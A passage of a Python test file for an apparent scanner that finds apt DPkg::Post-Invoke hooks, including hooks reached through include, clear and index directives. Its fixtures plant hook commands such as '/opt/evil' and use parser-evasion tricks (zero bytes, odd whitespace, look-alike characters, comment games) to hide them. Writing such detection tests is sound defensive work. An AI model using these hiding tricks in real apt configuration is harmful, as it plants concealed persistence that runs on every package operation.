        pytest.param("#clear DPkg::Post-Invoke::;", id="name_ending_in_colons"),
        pytest.param("#clear DPkg::Options;", id="another_option"),
        pytest.param("#clear DPkg::Post-Invoke::agent::part;", id="below_the_entry"),
        pytest.param('#clear "DPkg::Post" "-Invoke";', id="name_in_two_strings"),
        pytest.param("#clear DPkg::Post-Invoke {\n};", id="statement_with_a_brace"),
        pytest.param(
            '#clear "DPkg::Post-Invoke"\x0b// note\n;', id="vertical_tab_at_the_name"
        ),
        pytest.param('"" { #clear DPkg::Options; };', id="in_a_scope_without_a_name"),
        pytest.param("Foo #clear;", id="clear_as_the_value_of_a_name"),
    ],
)
def test_hook_stays_a_row_where_a_clear_removes_nothing(
    tmp_path: Path, directive: str
) -> None:
    """A #clear of another name, or a word apt takes for a plain value, keeps it."""
    config = 'DPkg::Post-Invoke::agent "/opt/evil";\n' + directive + "\n"

    assert _rows(tmp_path, config) == [("DPkg::Post-Invoke::agent", "/opt/evil")]


def test_hook_above_the_index_of_a_part_stays_whatever_follows(tmp_path: Path) -> None:
    """apt may stop a part at an index directive, so a #clear below it is in doubt."""
    config = (
        _post_invoke("/opt/above")
        + '#x-apt-configure-index "/opt/index"; '
        + _post_invoke("/opt/below")
        + "#clear DPkg::Post-Invoke;\n"
        + 'DPkg::Post-Invoke::agent "/opt/last";\n'
    )

    assert _rows(tmp_path, config) == [
        ("DPkg::Post-Invoke", "/opt/above"),
        ("DPkg::Post-Invoke::agent", "/opt/last"),
    ]


@pytest.mark.parametrize(
    ("files", "site"),
    [
        pytest.param(
            {
                _DROP_IN_FILE: _INCLUDING_B,
                "opt/b.conf": _ABOVE_INDEX + '#include "/opt/missing.conf";\n',
            },
            "/opt/b.conf",
            id="missing_include",
        ),
        pytest.param(
            {_DROP_IN_FILE: _INCLUDING_B, "opt/b.conf": _ABOVE_INDEX + "[bad;\n"},
            "/opt/b.conf",
            id="rejected_statement",
        ),
        pytest.param(
            {
                _DROP_IN_FILE: _INCLUDING_B,
                "opt/b.conf": _ABOVE_INDEX + '#include "/opt/chain/1.conf";\n',
                **_chain(12),
            },
            "/opt/chain/10.conf",
            id="include_past_the_depth",
        ),
        pytest.param(
            {
                _DROP_IN_FILE: '#include "/opt/d/";\n' + _OWN,
                "opt/d/10x": _ABOVE_INDEX + "[bad;\n",
            },
            "/opt/d/10x",
            id="file_of_an_included_folder",
        ),
        pytest.param(
            {"etc/apt/apt.conf": _INCLUDING_B, "opt/b.conf": _ABOVE_INDEX + "[bad;\n"},
            "/opt/b.conf",
            id="included_by_the_main_file",
        ),
    ],
)
def test_refusal_below_an_index_of_an_included_file_sets_no_hook(
    tmp_path: Path, files: dict[str, str], site: str
) -> None:
    """An index failing in an included file refuses, and so does a refusal below it."""
    context = linux_context(tmp_path, {**_PROGRAMS_HELD, **files})

    assert _commands(context) == []
    assert _refusals() == [site]


def test_hooks_below_an_index_of_an_included_file_are_rows(tmp_path: Path) -> None:
    """apt runs hooks only where the index of an included file loads, read in full."""
    files = {"opt/b.conf": _ABOVE_INDEX + _post_invoke("/opt/below")}
    context = _drop_in_context(tmp_path, _INCLUDING_B, files)

    assert _commands(context) == ["/opt/own", "/opt/above", "/opt/below"]
    assert ledger.failures() == ()


def test_main_file_named_below_an_index_of_an_included_file_is_the_one_read(
    tmp_path: Path,
) -> None:
    """A main file named below the index of an included file is the one apt reads."""
    files = {
        "opt/b.conf": _ABOVE_INDEX + 'Dir::Etc::main "/opt/main.conf";\n',
        "opt/main.conf": _post_invoke("/opt/main"),
        "etc/apt/apt.conf": _post_invoke("/opt/default"),
    }
    context = _drop_in_context(tmp_path, _INCLUDING_B, files)

    assert _commands(context) == ["/opt/own", "/opt/above", "/opt/main"]


@pytest.mark.parametrize(
    "config",
    [
        pytest.param(
            b'DPkg::Post-Invoke::a\xff "/opt/evil";\n'
            b"#clear DPkg::Post-Invoke::a\\xff;\n",
            id="byte_cleared_by_its_spelling",
        ),
        pytest.param(
            b'DPkg::Post-Invoke::a\\xff "/opt/evil";\nDPkg::Post-Invoke::a\xff "";\n',
            id="spelling_emptied_by_the_byte",
        ),
    ],
)
def test_name_that_may_spell_an_undecodable_byte_removes_nothing(
    tmp_path: Path, config: bytes
) -> None:
    """The scan shows a byte outside UTF-8 as an escape a name may also spell out."""
    assert _byte_rows(tmp_path, config) == [("DPkg::Post-Invoke::a\\xff", "/opt/evil")]


def test_backslash_outside_a_byte_escape_is_a_plain_character(tmp_path: Path) -> None:
    """A name with a backslash that starts no byte escape is cleared like any other."""
    config = (
        'DPkg::Post-Invoke::a\\b "/opt/cleared";\n#clear DPkg::Post-Invoke::a\\b;\n'
    )

    assert _rows(tmp_path, config) == []


def test_names_differ_where_apt_tells_them_apart(tmp_path: Path) -> None:
    """apt folds the case of ASCII letters alone, so a Kelvin sign is its own name."""
    option = "DPkg::Post-Invoke::\N{KELVIN SIGN}"
    config = f'{option} "/opt/evil";\nDPkg::Post-Invoke::k "";\n'

    assert _rows(tmp_path, config) == [(option, "/opt/evil")]


@pytest.mark.parametrize(
    ("config", "option"),
    [
        pytest.param(
            'DPkg::Post-Invoke::agent%00::part "/opt/evil";\n',
            "DPkg::Post-Invoke::agent",
            id="in_an_option",
        ),
        pytest.param(
            'DPkg::Post-Invoke::agent%00 { "/opt/evil"; };\n',
            "DPkg::Post-Invoke::agent",
            id="in_a_scope",
        ),
        pytest.param(
            'DPkg::Post-Invoke::agent%00 { part { "/opt/evil"; }; };\n',
            "DPkg::Post-Invoke::agent",
            id="in_a_scope_around_another",
        ),
        pytest.param(
            'DPkg::Post-Invoke:: "/opt/evil"\x00 junk junk;\n;\n',
            "DPkg::Post-Invoke",
            id="in_a_line",
        ),
    ],
)
def test_name_and_line_end_at_a_zero_byte(
    tmp_path: Path, config: str, option: str
) -> None:
    """A zero byte ends a name, and it ends the piece of a line it stands in."""
    assert _rows(tmp_path, config) == [(option, "/opt/evil")]


@pytest.mark.parametrize(
    ("config", "commands"),
    [
        pytest.param(
            'Foo "1";\x0bDPkg::Post-Invoke {"/opt/evil";};\n',
            ["/opt/evil"],
            id="vertical_tab_before_a_mark",
        ),
        pytest.param(
            'Foo "1";\x0bDPkg::Post-Invoke\n{"/opt/inert";};\n',
            [],
            id="vertical_tab_behind_the_last_mark",
        ),
        pytest.param(
            'Foo "1";\rDPkg::Post-Invoke\n{"/opt/inert";};\n',
            [],
            id="carriage_return_behind_the_last_mark",
        ),
        pytest.param(
            '\x0bDPkg::Post-Invoke\r\n{"/opt/evil";};\r\n',
            ["/opt/evil"],
            id="blanks_at_the_ends_of_a_line",
        ),
        pytest.param(
            '// note\rDPkg::Post-Invoke {"/opt/inert";};\n',
            [],
            id="carriage_return_inside_a_comment",
        ),
    ],
)
def test_blanks_start_a_statement_the_way_apt_strips_them(
    tmp_path: Path, config: str, commands: list[str]
) -> None:
    """A blank apt leaves in front of a statement takes the place of its name."""
    assert [command for _, command in _rows(tmp_path, config)] == commands


@pytest.mark.parametrize(
    ("config", "option"),
    [
        pytest.param(
            'DPkg::Post-Invoke:: { "/opt/evil"; };\n',
            "DPkg::Post-Invoke::::",
            id="scope_ending_in_colons",
        ),
        pytest.param(
            'DPkg::Post-Invoke: { part "/opt/evil"; };\n',
            "DPkg::Post-Invoke:::part",
            id="scope_ending_in_a_colon",
        ),
        pytest.param(
            'DPkg::Post-Invoke::::part "/opt/evil";\n',
            "DPkg::Post-Invoke::::part",
            id="four_colons",
        ),
    ],
)
def test_colons_behind_a_separator_belong_to_the_name_of_an_entry(
    tmp_path: Path, config: str, option: str
) -> None:
    """apt looks for the next separator from the second character of a part on."""
    assert _rows(tmp_path, config) == [(option, "/opt/evil")]


def test_block_comment_hides_every_line_up_to_its_end(tmp_path: Path) -> None:
    """A block comment runs over lines to its end mark, or to the end of the file."""
    config = """\
/* DPkg::Post-Invoke {"/opt/first.sh";};
DPkg::Post-Invoke {"/opt/middle.sh";};
DPkg::Post-Invoke {"/opt/last.sh";}; */ DPkg::Post-Invoke {"/opt/after.sh";};
DPkg::Post-Invoke {"/opt/kept.sh";}; /* left open
DPkg::Post-Invoke {"/opt/inside.sh";};
"""

    commands = [command for _, command in _rows(tmp_path, config)]

    assert commands == ["/opt/after.sh", "/opt/kept.sh"]


def test_drop_in_with_a_colon_in_its_name_is_read(tmp_path: Path) -> None:
    """apt takes a colon for a character of a plain file name."""
    stored = f"etc/apt/apt.conf.d/{encode_component('99:agent')}"
    context = linux_context(tmp_path, {stored: _post_invoke("/opt/agent/run.sh")})

    paths = [finding.path for finding in AptHook(context).run()]

    assert paths == ["/etc/apt/apt.conf.d/99:agent [DPkg::Post-Invoke]"]


@pytest.mark.parametrize(
    ("padding", "commands", "refusals"),
    [
        pytest.param(
            "a{" * _OPEN_SCOPES + '"x";' * _OPEN_SCOPES + "};" * _OPEN_SCOPES,
            ["/opt/late"],
            [],
            id="open_scopes",
        ),
        pytest.param(
            "a " * _WAITING_WORDS + '"x"' * _WAITING_WORDS + ";\n",
            [],
            [_DROP_IN],
            id="waiting_words_apt_rejects",
        ),
    ],
)
def test_megabyte_of_scopes_or_words_ahead_of_strings_is_read_in_one_pass(
    tmp_path: Path, padding: str, commands: list[str], refusals: list[str]
) -> None:
    """A file of open scopes or words ahead of as many strings is read to its end."""
    context = _drop_in_context(tmp_path, padding + _post_invoke("/opt/late"))

    assert _commands(context) == commands
    assert _refusals() == refusals


@pytest.mark.parametrize(
    ("config", "rows"),
    [
        pytest.param(
            _APPENDED_STRING + b"a" * _RUN_ON_FILL + b'\nb";\n',
            [("DPkg::Post-Invoke", "a" * _RUN_ON_FILL + "\nb")],
            id="full_piece_runs_on_with_its_newline",
        ),
        pytest.param(
            _full_piece(b'Foo "1";\0', b"x") + _post_invoke("/opt/evil").encode(),
            [("DPkg::Post-Invoke", "/opt/evil")],
            id="zero_byte_ends_its_piece",
        ),
        pytest.param(
            _full_piece(b"// c\0", b"x") + _post_invoke("/opt/evil").encode(),
            [("DPkg::Post-Invoke", "/opt/evil")],
            id="zero_byte_in_a_comment_ends_its_piece",
        ),
        pytest.param(
            _full_piece(b"\0", b"p") + _post_invoke("/opt/evil").encode(),
            [("DPkg::Post-Invoke", "/opt/evil")],
            id="zero_byte_first",
        ),
        pytest.param(
            b'Foo "1";\0' + b"x" * 100 + _post_invoke("/opt/inert").encode(),
            [],
            id="zero_byte_ahead_of_a_hook_in_one_piece",
        ),
        pytest.param(
            _full_piece(b"// ", b"c", b"\n") + _post_invoke("/opt/inert").encode(),
            [],
            id="comment_running_on_into_a_hook",
        ),
        pytest.param(
            _full_piece(_OPEN_HOOK, b"x", _HOOK_CLOSE),
            [],
            id="line_running_on_where_the_file_ends",
        ),
        pytest.param(
            _OPEN_HOOK + b"x" * (_HOOK_FILL - 1) + _HOOK_CLOSE,
            [("DPkg::Post-Invoke", "/opt/evil" + "x" * (_HOOK_FILL - 1))],
            id="line_one_byte_short_of_a_piece_at_the_end",
        ),
    ],
)
def test_line_is_read_in_the_pieces_apt_reads(
    tmp_path: Path, config: bytes, rows: list[tuple[str, str]]
) -> None:
    """apt joins a full piece to the next one and ends a piece at a zero byte."""
    assert _byte_rows(tmp_path, config) == rows


@pytest.mark.parametrize(
    "line",
    [
        pytest.param('#include "/opt/conf.d";', id="directory_without_a_slash"),
        pytest.param('#include "/opt/file.conf/";', id="file_with_a_slash"),
        pytest.param('#include "/";', id="root"),
        pytest.param('#include "//";', id="two_slashes"),
        pytest.param('#include "/opt/missing.conf";', id="missing_file"),
        pytest.param('#include "/opt/missing.d/";', id="missing_directory"),
        pytest.param('#include "/srv/company/apt.conf";', id="folder_the_root_lacks"),
    ],
)
def test_include_of_the_other_kind_or_of_nothing_sets_no_hook(
    tmp_path: Path, line: str
) -> None:
    """apt reads a path ending in a slash as a directory and any other as a file."""
    files = {
        **_PROGRAMS_HELD,
        "opt/conf.d/10hook": _post_invoke("/opt/from-dir"),
        "opt/file.conf": _post_invoke("/opt/from-file"),
    }
    context = _drop_in_context(tmp_path, line + "\n" + _post_invoke("/opt/own"), files)

    assert AptHook(context).run() == []
    assert _refusals() == [_DROP_IN]


def test_include_the_tree_knows_nothing_about_adds_nothing(tmp_path: Path) -> None:
    """A triage tree may lack an included file, so its absence refuses nothing."""
    config = '#include "/opt/missing.conf";\n' + _post_invoke("/opt/own")

    assert _rows(tmp_path, config) == [("DPkg::Post-Invoke", "/opt/own")]
    assert ledger.failures() == ()


def test_spellings_of_one_included_file_take_one_place_under_the_cap(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The cap counts included files by the path they really have."""
    monkeypatch.setattr(package_hooks, "_MAX_INCLUDE_TARGETS", 2)
    config = "".join(
        f'#include "{path}";\n'
        for path in ("/opt/a.conf", "/opt/x/../a.conf", "/opt//a.conf", "/opt/b.conf")
    )
    files = {f"opt/{name}.conf": _post_invoke(f"/opt/{name}") for name in "ab"}
    context = linux_context(tmp_path, {"etc/apt/apt.conf": config, **files})

    assert _commands(context) == ["/opt/a", "/opt/b"]
    assert ledger.failures() == ()


def test_include_path_parts_past_the_budget_are_recorded_as_lost(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The parts of include paths one host resolves are capped, and the cut recorded."""
    monkeypatch.setattr(package_hooks, "_MAX_HOST_LOOKUP_PARTS", 5)
    config = (
        '#include "/opt/a.conf";\n#include "/opt/x/y/b.conf";\n'
        '#include "/opt/c.conf";\n'
    )
    files = {f"opt/{name}.conf": _post_invoke(f"/opt/{name}") for name in "ac"}
    context = linux_context(tmp_path, {"etc/apt/apt.conf": config, **files})

    assert _commands(context) == ["/opt/a"]
    (failure,) = ledger.failures()
    assert (failure.artifact, failure.error) == (
        "/etc/apt/apt.conf",
        "the paths the configuration of this host leads to have more than 5 "
        "parts to look up, and the rest was left unread",
    )


def test_budget_cut_records_that_the_host_has_more_parts_to_look_up(
    tmp_path: Path,
) -> None:
    """A cut of the parts budget records that the host has more parts to look up."""
    spellings = "".join(
        f'#include "/opt/d/{"./" * 27}{"/" * blank}../x.conf";\n'
        for blank in range(_SPELLINGS_PAST_THE_BUDGET)
    )
    files = {"opt/d/keep": "", "opt/x.conf": _post_invoke("/opt/x")}
    context = _drop_in_context(tmp_path, spellings, files)

    assert _commands(context) == ["/opt/x"]
    (failure,) = ledger.failures()
    assert (failure.artifact, failure.error) == (
        _DROP_IN,
        "the paths the configuration of this host leads to have more than 32768 "
        "parts to look up, and the rest was left unread",
    )


def test_command_a_list_holds_many_times_is_one_row(tmp_path: Path) -> None:
    """apt runs each copy of an entry, and the rows hold each command once."""
    config = 'DPkg::Post-Invoke { "/opt/evil"; "/opt/other"; "/opt/evil"; };\n'

    assert _rows(tmp_path, config) == [
        ("DPkg::Post-Invoke", "/opt/evil"),
        ("DPkg::Post-Invoke", "/opt/other"),
    ]


def test_file_included_under_several_spellings_is_read_once(tmp_path: Path) -> None:
    """Spellings of one path with extra slashes and parent steps name one file."""
    config = (
        '#include "/opt/agent/apt.conf";\n'
        '#include "/opt/agent/../agent/apt.conf";\n'
        '#include "/opt//agent/apt.conf";\n'
    )
    context = linux_context(
        tmp_path,
        {
            "etc/apt/apt.conf": config,
            "opt/agent/apt.conf": _post_invoke("/opt/agent/after.sh"),
        },
    )

    findings = AptHook(context).run()

    assert [(f.path, f.value) for f in findings] == [
        ("/opt/agent/apt.conf [DPkg::Post-Invoke]", "/opt/agent/after.sh")
    ]


def test_file_included_through_a_link_is_read_once(tmp_path: Path) -> None:
    """A link and the file it points to are one file to the include lines."""
    config = '#include "/opt/agent/apt.conf";\n#include "/etc/apt/linked.conf";\n'
    context = linked_context(
        tmp_path,
        {
            "etc/apt/apt.conf": config,
            "opt/agent/apt.conf": _post_invoke("/opt/agent/after.sh"),
        },
        {"/etc/apt/linked.conf": "/opt/agent/apt.conf"},
    )

    paths = [finding.path for finding in AptHook(context).run()]

    assert paths == ["/opt/agent/apt.conf [DPkg::Post-Invoke]"]


def test_directory_included_by_several_lines_is_listed_once(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A directory an earlier include line named is passed over unlisted."""
    config = (
        '#include "/opt/conf.d/";\n'
        '#include "/opt/conf.d/";\n'
        '#include "/opt/conf.d//";\n'
        '#include "/opt/x/../conf.d/";\n'
    )
    context = linux_context(
        tmp_path,
        {
            "etc/apt/apt.conf": config,
            "opt/conf.d/10hook": _post_invoke("/opt/agent/read.sh"),
        },
    )
    listed = _recorded(monkeypatch, context, "list_names")

    assert _commands(context) == ["/opt/agent/read.sh"]
    assert listed == ["/opt/conf.d"]


def test_file_included_by_name_and_with_its_directory_is_read_once(
    tmp_path: Path,
) -> None:
    """A file an include line names is passed over in its directory further down."""
    config = '#include "/opt/conf.d/10hook";\n#include "/opt/conf.d/";\n'
    context = linux_context(
        tmp_path,
        {
            "etc/apt/apt.conf": config,
            "opt/conf.d/10hook": _post_invoke("/opt/agent/named.sh"),
            "opt/conf.d/20hook": _post_invoke("/opt/agent/listed.sh"),
        },
    )

    assert _commands(context) == ["/opt/agent/named.sh", "/opt/agent/listed.sh"]


def test_include_paths_past_the_cap_are_recorded_as_lost(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The include paths of one host are capped, and the cut is recorded."""
    monkeypatch.setattr(package_hooks, "_MAX_INCLUDE_TARGETS", 2)
    files = {f"opt/{name}.conf": _post_invoke(f"/opt/{name}") for name in "abc"}
    files["etc/apt/apt.conf"] = "".join(
        f'#include "/opt/{name}.conf";\n' for name in "abc"
    )

    assert _commands(linux_context(tmp_path, files)) == ["/opt/a", "/opt/b"]
    (failure,) = ledger.failures()
    assert (failure.check_id, failure.artifact) == ("apt_hook", "/etc/apt/apt.conf")
    assert "left unread" in failure.error


def test_include_path_longer_than_the_kernel_takes_is_refused_unread(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """open() fails on a path past the length limit, so apt refuses the setup there."""
    long_path = _path_of_bytes(_PATH_MAX_BYTES + 1)
    config = f'#include "{long_path}";\n' + _post_invoke("/opt/main")
    context = linux_context(tmp_path, {"etc/apt/apt.conf": config})
    looked_up = _recorded(monkeypatch, context, "is_dir")

    assert _commands(context) == []
    assert _refusals() == ["/etc/apt/apt.conf"]
    assert long_path not in looked_up


@pytest.mark.parametrize(
    ("path", "refused"),
    [
        pytest.param(_path_of_bytes(_PATH_MAX_BYTES), False, id="at_the_limit"),
        pytest.param(_path_of_bytes(_PATH_MAX_BYTES + 1), True, id="past_the_limit"),
        pytest.param("/" + "é" * 2048, True, id="past_the_limit_in_bytes"),
    ],
)
def test_include_path_is_refused_past_the_bytes_the_kernel_takes(
    tmp_path: Path, path: str, refused: bool
) -> None:
    """The kernel takes a path of 4095 bytes, and apt refuses an include of more."""
    config = f'#include "{path}";\n' + _post_invoke("/opt/main")
    context = _drop_in_context(tmp_path, config)

    assert _commands(context) == ([] if refused else ["/opt/main"])
    assert _refusals() == ([_DROP_IN] if refused else [])


@pytest.mark.parametrize(
    ("line", "files"),
    [
        pytest.param('#include "/dev/null";', {}, id="dev_null"),
        pytest.param(
            '#include "/dev/null";\n#include "/dev/zero";',
            {"dev/.keep": ""},
            id="devices_below_a_held_dev",
        ),
        pytest.param('#include "/proc/self/environ";', {}, id="proc"),
        pytest.param('#include "/sys/kernel/apt.conf";', {}, id="sys"),
        pytest.param('#include "/run/apt/";', {"run/.keep": ""}, id="folder_on_run"),
    ],
)
def test_include_on_a_filesystem_of_the_running_host_refuses_nothing(
    tmp_path: Path, line: str, files: dict[str, str]
) -> None:
    """The filesystems below /dev, /proc, /sys and /run are missing from an image."""
    config = line + "\n" + _post_invoke("/opt/evil")
    context = _drop_in_context(tmp_path, config, {**_PROGRAMS_HELD, **files})

    assert _commands(context) == ["/opt/evil"]
    assert ledger.failures() == ()


def test_include_below_a_folder_the_image_holds_empty_refuses_nothing(
    tmp_path: Path,
) -> None:
    """A folder an image holds empty may be the mount point of a filesystem it lacks."""
    config = '#include "/srv/company/apt.conf";\n' + _post_invoke("/opt/evil")
    (tmp_path / _IMAGE_FOLDER / "srv").mkdir(parents=True)
    context = _drop_in_context(tmp_path, config, _PROGRAMS_HELD)

    assert _commands(context) == ["/opt/evil"]
    assert ledger.failures() == ()


@pytest.mark.parametrize(
    ("line", "files"),
    [
        pytest.param(
            '#include "/opt/missing.conf";', _PROGRAMS_HELD, id="missing_file"
        ),
        pytest.param(
            '#include "/opt/bad.conf";',
            {"opt/bad.conf": "[bad;\n"},
            id="file_apt_rejects",
        ),
        pytest.param(
            '#include "/opt/d";',
            {"opt/d/x": "", **_PROGRAMS_HELD},
            id="folder_named_as_a_file",
        ),
    ],
)
def test_include_refused_below_the_index_of_a_part_leaves_the_hooks_above_it(
    tmp_path: Path, line: str, files: dict[str, str]
) -> None:
    """apt may stop a part at a failing index, short of an include it refuses."""
    context = _drop_in_context(tmp_path, _ABOVE_INDEX + line + "\n", files)

    assert _commands(context) == ["/opt/above"]
    assert ledger.failures() == ()


def test_main_file_named_elsewhere_by_a_drop_in_leaves_apt_conf_unread(
    tmp_path: Path,
) -> None:
    """apt reads the main file Dir::Etc::main names, and leaves apt.conf unread."""
    config = 'Dir::Etc::main "/etc/apt/none.conf";\n' + _post_invoke("/opt/evil")
    context = _drop_in_context(tmp_path, config, {"etc/apt/apt.conf": "[bad;\n"})

    findings = AptHook(context).run()

    assert [(f.path, f.value) for f in findings] == [
        (f"{_DROP_IN} [DPkg::Post-Invoke]", "/opt/evil")
    ]
    assert ledger.failures() == ()


@pytest.mark.parametrize(
    ("settings", "commands"),
    [
        pytest.param("", ["/opt/default"], id="defaults"),
        pytest.param(
            'Dir::Etc::main "/opt/main.conf";', ["/opt/opt-main"], id="main_absolute"
        ),
        pytest.param('Dir::Etc "/srv/etc/";', ["/opt/srv-etc"], id="etc_absolute"),
        pytest.param(
            'Dir::Etc "/srv/etc";', ["/opt/srv-etc"], id="etc_without_a_slash"
        ),
        pytest.param(
            'Dir::Etc "/srv/etc"; Dir::Etc::main "main.conf";',
            ["/opt/srv-etc-main"],
            id="main_below_etc",
        ),
        pytest.param(
            'Dir "/srv/"; Dir::Etc "etc/";', ["/opt/srv-etc"], id="etc_below_dir"
        ),
        pytest.param(
            '#clear Dir::Etc; Dir "/srv/"; Dir::Etc::main "apt.conf";',
            ["/opt/srv"],
            id="main_below_dir_once_etc_is_cleared",
        ),
        pytest.param("#clear Dir::Etc::main;", [], id="main_cleared"),
        pytest.param('Dir::Etc::main "./main.conf";', [], id="main_relative"),
        pytest.param(
            'Dir::Etc::main "/srv/./x//main.conf";',
            ["/opt/srv-x"],
            id="dot_parts_and_slashes",
        ),
        pytest.param(
            'Binary::apt::Dir::Etc::main "/opt/main.conf";',
            ["/opt/default"],
            id="scope_of_a_program",
        ),
        pytest.param(
            '#include "/opt/names.conf";', ["/opt/opt-main"], id="set_in_an_include"
        ),
    ],
)
def test_main_file_is_read_where_the_settings_of_the_parts_lead(
    tmp_path: Path, settings: str, commands: list[str]
) -> None:
    """apt builds the path of its main file from Dir settings the parts leave."""
    candidates = {
        "etc/apt/apt.conf": _post_invoke("/opt/default"),
        "opt/main.conf": _post_invoke("/opt/opt-main"),
        "opt/names.conf": 'Dir::Etc::main "/opt/main.conf";\n',
        "srv/apt.conf": _post_invoke("/opt/srv"),
        "srv/etc/apt.conf": _post_invoke("/opt/srv-etc"),
        "srv/etc/main.conf": _post_invoke("/opt/srv-etc-main"),
        "srv/x/main.conf": _post_invoke("/opt/srv-x"),
    }
    context = _drop_in_context(tmp_path, settings + "\n", candidates)

    assert _commands(context) == commands


def test_main_file_an_index_leaves_open_is_read_and_refuses_nothing(
    tmp_path: Path,
) -> None:
    """Each main file an index directive leaves possible is read, refusing nothing."""
    config = '#x-apt-configure-index "/none";\nDir::Etc::main "/opt/main.conf";\n'
    files = {"etc/apt/apt.conf": "[bad;\n", "opt/main.conf": _post_invoke("/opt/m")}
    context = _drop_in_context(tmp_path, config, files)

    assert _commands(context) == ["/opt/m"]
    assert ledger.failures() == ()


@pytest.mark.parametrize(
    ("files", "commands"),
    [
        pytest.param(
            {
                _DROP_IN_FILE: '#x-apt-configure-index "/index";\n'
                'Dir::Etc::main "/opt/m1.conf";\n'
                '#x-apt-configure-index "/none";\n'
                'Dir::Etc::main "/opt/m2.conf";\n'
            },
            ["/opt/m2", "/opt/default", "/opt/m1"],
            id="one_part",
        ),
        pytest.param(
            {
                "etc/apt/apt.conf.d/10a": '#x-apt-configure-index "/index";\n'
                'Dir::Etc::main "/opt/m1.conf";\n',
                "etc/apt/apt.conf.d/20b": '#x-apt-configure-index "/none";\n'
                'Dir::Etc::main "/opt/m2.conf";\n',
            },
            ["/opt/m2", "/opt/m1", "/opt/default"],
            id="two_parts",
        ),
    ],
)
def test_main_file_of_each_mix_of_loading_and_failing_indexes_is_read(
    tmp_path: Path, files: dict[str, str], commands: list[str]
) -> None:
    """apt reads a part up to the first index that fails, which may be any of them."""
    held = {
        "etc/apt/apt.conf": _post_invoke("/opt/default"),
        "opt/m1.conf": _post_invoke("/opt/m1"),
        "opt/m2.conf": _post_invoke("/opt/m2"),
    }

    assert _commands(linux_context(tmp_path, {**held, **files})) == commands
    assert ledger.failures() == ()


def test_main_files_past_the_cap_are_recorded_as_lost(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The main files the parts leave possible are capped, and the cut recorded."""
    monkeypatch.setattr(package_hooks, "_MAX_MAIN_FILE_CHOICES", 1)
    config = '#x-apt-configure-index "/none";\nDir::Etc::main "/opt/m1.conf";\n'
    files = {
        "etc/apt/apt.conf": _post_invoke("/opt/default"),
        "opt/m1.conf": _post_invoke("/opt/m1"),
    }

    assert _commands(_drop_in_context(tmp_path, config, files)) == ["/opt/m1"]
    (failure,) = ledger.failures()
    assert (failure.artifact, failure.error) == (
        _DROP_IN,
        "the settings up to this file leave more than 1 main files possible, and "
        "the rest was left unread",
    )


def test_main_file_kept_beside_a_cut_choice_refuses_nothing(tmp_path: Path) -> None:
    """A main file apt rejects refuses nothing where the cap left out another one."""
    index = '#x-apt-configure-index "/none";\n'
    lines = ['Dir::Etc::main "/opt/bad.conf"; Dir::Etc "/e0";\n', index]
    for etc in range(1, 7):
        lines += [f'Dir::Etc "/e{etc}";\n', index]
    lines += ['Dir::Etc::main "/opt/good.conf";\n', index]
    lines += ['Dir::Etc::main "/opt/bad.conf"; Dir::Etc "/e8";\n', _OWN]
    files = {
        **_PROGRAMS_HELD,
        "opt/bad.conf": "[bad;\n",
        "opt/good.conf": _post_invoke("/opt/good"),
    }

    assert _commands(_drop_in_context(tmp_path, "".join(lines), files)) == ["/opt/own"]
    (failure,) = ledger.failures()
    assert (failure.artifact, failure.error) == (
        _DROP_IN,
        "the settings up to this file leave more than 8 main files possible, and "
        "the rest was left unread",
    )


@pytest.mark.parametrize(
    ("main_file", "commands", "refused"),
    [
        pytest.param("[bad;\n", [], True, id="file_apt_rejects"),
        pytest.param(
            _post_invoke("/opt/main"), ["/opt/own", "/opt/main"], False, id="read_file"
        ),
    ],
)
def test_main_file_a_later_part_names_after_a_cut_is_read(
    tmp_path: Path, main_file: str, commands: list[str], refused: bool
) -> None:
    """A part setting RootDir and the main file after a cut fixes the file apt reads."""
    index = '#x-apt-configure-index "/none";\n'
    lines = [f'Dir::Etc "/e{etc}";\n{index}' for etc in range(12)]
    files = {
        **_PROGRAMS_HELD,
        "etc/apt/apt.conf.d/zz": 'RootDir "/"; Dir::Etc::main "/opt/main.conf";\n',
        "opt/main.conf": main_file,
    }

    context = _drop_in_context(tmp_path, "".join([*lines, _OWN]), files)

    assert _commands(context) == commands
    assert _refusals() == (["/opt/main.conf"] if refused else [])


@pytest.mark.parametrize(
    ("settings", "commands"),
    [
        pytest.param('Dir::Etc::main "/dev/null.conf";', [], id="file_apt_rejects"),
        pytest.param('Dir::Etc::main "/dev/nullx";', [], id="file_with_a_hook"),
        pytest.param(
            'Dir ""; Dir::Etc ""; Dir::Etc::main "/dev/nullx";',
            [],
            id="normalised_result",
        ),
        pytest.param(
            'RootDir "/opt/root"; Dir::Etc::main "/dev/nullx";',
            ["/opt/rooted-null"],
            id="below_the_root_folder",
        ),
        pytest.param(
            'RootDir "/opt/root"; Dir::Etc "/dev"; Dir::Etc::main "nullx";',
            ["/opt/rooted-null"],
            id="joined_below_the_root_folder",
        ),
        pytest.param(
            'RootDir "/opt/root"; Dir ""; Dir::Etc ""; Dir::Etc::main "/dev/nullx";',
            ["/opt/rooted-nullx"],
            id="unjoined_below_the_root_folder",
        ),
        pytest.param(
            'RootDir "/opt/root"; Dir::Etc "/dev//"; Dir::Etc::main "nullx";',
            ["/opt/rooted-nullx"],
            id="joined_through_two_slashes",
        ),
    ],
)
def test_main_file_named_behind_dev_null_is_dev_null(
    tmp_path: Path, settings: str, commands: list[str]
) -> None:
    """apt cuts a main file path that starts with /dev/null where FindFile does."""
    files = {
        **_PROGRAMS_HELD,
        "dev/null.conf": "[bad;\n",
        "dev/nullx": _post_invoke("/opt/nullx"),
        "opt/root/dev/null": _post_invoke("/opt/rooted-null"),
        "opt/root/dev/nullx": _post_invoke("/opt/rooted-nullx"),
    }
    context = _drop_in_context(tmp_path, settings + "\n" + _OWN, files)

    assert _commands(context) == ["/opt/own", *commands]
    assert ledger.failures() == ()


@pytest.mark.parametrize(
    ("settings", "commands"),
    [
        pytest.param('RootDir "/opt/root/";', ["/opt/rooted"], id="with_a_slash"),
        pytest.param('RootDir "/opt/root";', ["/opt/rooted"], id="without_a_slash"),
        pytest.param('ROOTDIR "/opt/root";', ["/opt/rooted"], id="in_another_case"),
        pytest.param(
            'RootDir "/opt/root"; Dir::Etc::main "/m.conf";',
